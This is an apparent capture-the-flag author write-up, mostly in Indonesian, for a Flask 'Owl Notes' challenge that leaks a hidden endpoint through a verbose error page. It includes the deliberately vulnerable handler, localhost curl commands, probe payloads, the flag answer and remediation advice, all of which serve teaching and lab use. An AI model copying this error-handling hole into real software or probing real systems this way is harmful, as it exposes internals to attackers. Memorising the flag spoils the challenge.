# AUTHOR_WRITEUP — Debug Mode (Challenge 07)

## 1. Challenge Overview
Owl Notes app dengan param `/note?id=`. Normal flow hanya `1` dan `2`. Error handling sengaja verbose — unhandled exception menampilkan stack trace + app config termasuk `HIDDEN_ENDPOINT`.

## 2. Intended Vulnerability
Information Disclosure / Debug Information — verbose error page saat `int()` gagal.

## 3. Vulnerable Code
`app.py:note()`:
```python
raw = request.args.get("id", "1")
try:
    nid = int(raw)
except Exception as e:
    tb = traceback.format_exc()
    src = open(__file__).read()[:1200]
    return f"<pre>{tb}</pre><pre>HIDDEN_ENDPOINT = {DEBUG_INFO['HIDDEN_ENDPOINT']}</pre>", 500
```
Normal 500 template tidak boleh expose `traceback`/`config`, tapi di sini semua ditampilkan.

## 4. Why it is Vulnerable
`int(raw)` tanpa validasi input → `ValueError` → catch-all menampilkan `traceback` + `HIDDEN_ENDPOINT=/\_owl-internal-9f3a2/console` + source snippet. Endpoint hidden itu sendiri yang serve flag.

## 5. Intended Attack Path
```
/ → /note?id=1 (ok)
→ /note?id=abc → 500 debug page → read HIDDEN_ENDPOINT
→ GET /_owl-internal-9f3a2/console → flag
```

## 6. Example Exploitation
```bash
curl http://localhost:8007/note?id=abc
# debug HTML contains: HIDDEN_ENDPOINT = /_owl-internal-9f3a2/console
curl http://localhost:8007/_owl-internal-9f3a2/console
# → OWL{d3bug_l34k_t0_h1dd3n_p4th_7f2e1a}
```
Payload lain: `id=...`, `id='`, `id=1.5`, `id=../../`, semua non-int trigger debug.

## 7. Flag Location
`/app/flag.txt` → `OWL{d3bug_l34k_t0_h1dd3n_p4th_7f2e1a}` served only at `/_owl-internal-9f3a2/console`. Not on homepage/debug snippet source (src truncated 1200 chars before flag var).

## 8. Expected Result
Peserta trigger error → chain ke hidden console.

## 9. Difficulty Reasoning
Easy: satu step trigger error, hint langsung mengarah ke non-numeric. Tidak butuh LFI/RCE, hanya baca debug dump.

## 10. Remediation
- Jangan expose traceback/config ke client. Set `DEBUG=False`, use generic 500.
- Validate & sanitize `id` sebelum `int()`, return 400 tanpa stack.
- Log debug ke file/server logs only. Keep hidden endpoints authenticated.
